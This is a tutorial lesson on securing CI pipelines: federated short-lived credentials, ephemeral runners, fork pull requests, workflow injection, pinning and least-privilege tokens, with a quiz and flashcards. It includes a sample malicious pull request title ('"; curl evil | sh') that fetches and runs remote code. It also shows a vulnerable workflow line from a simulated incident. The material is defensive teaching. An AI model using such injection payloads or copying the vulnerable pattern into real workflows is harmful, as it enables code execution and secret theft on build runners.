---
title: Secure CI runners and pipeline credentials
minutes: 13
summary: Protect the machine that builds your code: short lived federated credentials, ephemeral runners, least privilege tokens, untrusted pull requests and injection in workflow files.
---

A pipeline holds the keys to production and runs code that strangers can propose. It is one of the best places to attack, so it deserves the same care as the systems it deploys.

## What you will learn

- Federated, short lived credentials instead of stored keys
- Ephemeral runners and what they isolate
- Untrusted pull requests and forks
- Injection through workflow inputs
- Pinning actions and images

## Stop storing long lived keys

A cloud access key saved as a CI secret is valid until someone rotates it, and anyone who can read the job logs or alter the workflow can try to steal it. Prefer **workload identity federation**, often called OIDC: the CI system issues a short lived signed token that names the repository and branch, and the cloud exchanges it for credentials that last minutes.

```yaml
permissions:
  id-token: write
  contents: read
steps:
  - uses: aws-actions/configure-aws-credentials@v4
    with:
      role-to-assume: arn:aws:iam::111122223333:role/deploy-prod
      aws-region: eu-west-1
```

In the cloud, the role trust policy should require the exact repository and the protected branch or environment, not just any repository of the organization.

## Runners should not remember

A shared, long lived runner keeps files, caches and credentials from earlier jobs. A malicious job can plant something for the next one. **Ephemeral runners** start clean for one job and are destroyed. For builds that must be trusted, use separate runners from those that build pull requests from outside contributors.

## Pull requests from forks

Code from a fork is untrusted. Do not give it secrets or write tokens. In GitHub Actions the `pull_request` event gives forks a read only token and no secrets, while `pull_request_target` runs with the base repository permissions and must never check out and run the fork code. Mixing the two is a well known way to leak secrets.

## Injection and pinning

Text from an issue title, branch name or pull request body can be pasted into a shell command by a template expression. A title such as `"; curl evil | sh` then runs on your runner. Pass untrusted values through environment variables and quote them, instead of expanding them into the script text.

Third party actions and base images change. Pin them to a full commit digest or image digest, and let a tool propose updates you review. A tag can be moved to different code; a digest cannot.

## Least privilege tokens

Set the default token permission to read only and grant write per job. A job that only runs tests never needs permission to push packages or create releases.

```diagram
title: Secure CI runners and pipeline credentials
node: t | Pipeline job | 0 | 0 | Runs on a runner. | Runs untrusted code. | service
node: o | Federated token | 1 | 0 | Short lived identity. | Trust too wide. | security
node: c | Cloud role | 2 | 0 | Scoped permissions. | Over permissive. | security
node: r | Ephemeral runner | 1 | 1 | Clean per job. | Reused state. | store
edge: t | o
edge: o | c
edge: t | r
```

## Incident: The title that ran a command

> **Incident:** A workflow echoed the pull request title straight into a shell step.

```console
$ cat .workflow/label.yml | grep title
run: echo "Checking ${{ github.event.pull_request.title }}"
(this is a simulated illustration, not a real incident)
(this is a simulated illustration, not a real incident)
```

A contributor opened a pull request whose title contained shell syntax, and it ran with the job token. The fix passed the title through an environment variable, reduced the token to read only, and moved the labeling job to a runner with no deploy credentials.

## Common mistakes

- Saving a cloud admin key as a CI secret with no expiry.
- Letting any repository in the organization assume the deploy role.
- Reusing one persistent runner for trusted and untrusted jobs.
- Pasting pull request text into shell commands.
- Referencing actions by a movable tag instead of a digest.

```quiz
Q: What is the main advantage of OIDC federation over a stored cloud key?
+ Credentials are short lived and tied to the repository and branch, so there is no long lived secret to steal
- It makes the pipeline run faster :: Speed is not the point. Safety is.
- It removes the need for a role :: A role is still used, it is assumed with a token.
- It encrypts the source code :: Federation is about identity, not encrypting code.
> A token valid for minutes and bound to a branch is much harder to abuse.

Q: Why use ephemeral runners?
+ Each job starts clean, so one job cannot leave files or credentials for the next
- They are always cheaper :: They can cost more. The benefit is isolation.
- They remove the need for logs :: Logs are still needed to understand a job.
- They allow longer jobs :: Duration is not the benefit.
> Isolation between jobs limits what a compromised job can reach.

Q: A workflow triggered by pull_request_target checks out the fork code and runs its tests. What is the risk?
+ Untrusted code runs with the base repository permissions and secrets
- The tests will be slow :: Speed is not the risk.
- The fork cannot be merged :: Merging is a separate step.
- The log will be too long :: Log length is not a security risk.
> Running fork code with privileged context is a known path to secret theft.

Q: Why pin a third party action to a digest?
+ A tag can be moved to different code, but a digest always names the same content
- Digests are shorter :: They are longer, not shorter.
- Tags are not allowed in workflows :: Tags are allowed, they are just mutable.
- Digests make the action faster :: Speed is unaffected.
> Pinning prevents silent changes to code that runs with your credentials.
```

```cards
What does OIDC federation replace? :: Long lived cloud keys stored as CI secrets
What should a role trust policy name? :: The exact repository and branch or environment
How do you pass untrusted text into a script? :: As a quoted environment variable, not by pasting into the script
Why pin to a digest? :: Tags can move, digests cannot
```
